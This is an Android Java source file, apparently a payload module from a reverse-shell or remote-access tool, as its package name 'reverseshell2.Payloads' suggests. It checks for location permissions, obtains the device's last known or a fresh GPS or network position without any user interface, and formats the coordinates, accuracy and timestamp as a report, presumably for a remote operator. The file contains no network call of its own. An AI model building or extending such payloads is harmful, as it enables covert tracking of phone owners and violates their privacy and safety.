package com.example.reverseshell2.Payloads;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Bundle;
import android.os.Looper;
import android.util.Log;

import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

import static android.content.Context.LOCATION_SERVICE;

/**
 * Localisation compatible mode headless (service sans Activity).
 * Utilise le dernier point connu puis tente une position fraiche GPS/reseau
 * avec un timeout court. Aucune dependance a Activity.runOnUiThread.
 */
public class locationManager {
    private static final String TAG = "locationManagerClass";
    private static final long FRESH_FIX_TIMEOUT_MS = 6000;

    Context context;
    Activity activity;
    LocationManager mLocationManager;

    public locationManager(Context context, Activity activity) {
        this.context = context;
        this.activity = activity;
    }

    public String getLocation() {
        if (context == null) {
            return "Localisation indisponible : contexte absent.";
        }
        boolean fine = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;
        boolean coarse = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_COARSE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;
        if (!fine && !coarse) {
            return "Localisation refusee : permission ACCESS_FINE_LOCATION / ACCESS_COARSE_LOCATION non accordee.";
        }

        mLocationManager = (LocationManager) context.getSystemService(LOCATION_SERVICE);
        if (mLocationManager == null) {
            return "Service de localisation indisponible sur l'appareil.";
        }

        Location last = bestLastKnown();
        if (last != null) {
            return formatLocation(last, "dernier point connu");
        }

        Location fresh = requestFreshFix(FRESH_FIX_TIMEOUT_MS);
        if (fresh != null) {
            return formatLocation(fresh, "position fraiche");
        }

        return "Position indisponible : aucun point GPS/reseau obtenu. "
                + "Verifiez que la localisation est activee (" + enabledProviders() + ").";
    }

    private Location bestLastKnown() {
        Location best = null;
        String[] providers = new String[]{
                LocationManager.GPS_PROVIDER,
                LocationManager.NETWORK_PROVIDER,
                LocationManager.PASSIVE_PROVIDER
        };
        for (String provider : providers) {
            try {
                if (!mLocationManager.isProviderEnabled(provider)) {
                    continue;
                }
                Location loc = mLocationManager.getLastKnownLocation(provider);
                if (loc != null && isBetter(loc, best)) {
                    best = loc;
                }
            } catch (SecurityException se) {
                Log.w(TAG, "Permission localisation refusee pour " + provider);
            } catch (Exception e) {
                Log.w(TAG, "getLastKnownLocation(" + provider + ") : " + e.getMessage());
            }
        }
        return best;
    }

    private static boolean isBetter(Location candidate, Location current) {
        if (current == null) {
            return true;
        }
        long dt = candidate.getTime() - current.getTime();
        if (dt > 60_000L) {
            return true;
        }
        if (dt < -60_000L) {
            return false;
        }
        if (candidate.hasAccuracy() && current.hasAccuracy()) {
            return candidate.getAccuracy() < current.getAccuracy();
        }
        return dt > 0;
    }

    private Location requestFreshFix(long timeoutMs) {
        final AtomicReference<Location> found = new AtomicReference<>();
        final CountDownLatch latch = new CountDownLatch(1);
        final List<LocationListener> listeners = new ArrayList<>();
        final List<String> providers = new ArrayList<>();

        try {
            if (mLocationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                providers.add(LocationManager.GPS_PROVIDER);
            }
            if (mLocationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                providers.add(LocationManager.NETWORK_PROVIDER);
            }
        } catch (Exception e) {
            Log.w(TAG, "Providers indisponibles : " + e.getMessage());
        }
        if (providers.isEmpty()) {
            return null;
        }

        for (final String provider : providers) {
            LocationListener listener = new LocationListener() {
                @Override
                public void onLocationChanged(Location location) {
                    if (location != null && found.compareAndSet(null, location)) {
                        latch.countDown();
                    }
                }

                @Override
                public void onStatusChanged(String s, int i, Bundle bundle) {
                }

                @Override
                public void onProviderEnabled(String s) {
                }

                @Override
                public void onProviderDisabled(String s) {
                }
            };
            try {
                mLocationManager.requestSingleUpdate(provider, listener, Looper.getMainLooper());
                listeners.add(listener);
            } catch (SecurityException se) {
                Log.w(TAG, "Permission refusee pour " + provider);
            } catch (Exception e) {
                Log.w(TAG, "requestSingleUpdate(" + provider + ") : " + e.getMessage());
            }
        }
        if (listeners.isEmpty()) {
            return null;
        }

        try {
            latch.await(timeoutMs, TimeUnit.MILLISECONDS);
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        } finally {
            for (LocationListener listener : listeners) {
                try {
                    mLocationManager.removeUpdates(listener);
                } catch (Exception ignored) {
                }
            }
        }
        return found.get();
    }

    private String enabledProviders() {
        try {
            List<String> enabled = mLocationManager.getProviders(true);
            if (enabled == null || enabled.isEmpty()) {
                return "aucun fournisseur actif";
            }
            return "fournisseurs actifs: " + android.text.TextUtils.join(", ", enabled);
        } catch (Exception e) {
            return "fournisseurs inconnus";
        }
    }

    private static String formatLocation(Location loc, String source) {
        String label;
        String provider = loc.getProvider() == null ? "?" : loc.getProvider();
        if (LocationManager.GPS_PROVIDER.equals(provider)) {
            label = "GPS Location";
        } else if (LocationManager.NETWORK_PROVIDER.equals(provider)) {
            label = "Network Location";
        } else {
            label = "Location";
        }
        StringBuilder sb = new StringBuilder();
        sb.append(label).append(" (").append(source).append(")\n");
        sb.append("Latitude is ").append(loc.getLatitude()).append("\n");
        sb.append("Longitude is ").append(loc.getLongitude()).append("\n");
        sb.append("Provider: ").append(provider).append("\n");
        if (loc.hasAccuracy()) {
            sb.append("Accuracy: ").append(Math.round(loc.getAccuracy())).append(" m\n");
        }
        sb.append("Time: ").append(new Date(loc.getTime()));
        return sb.toString();
    }
}
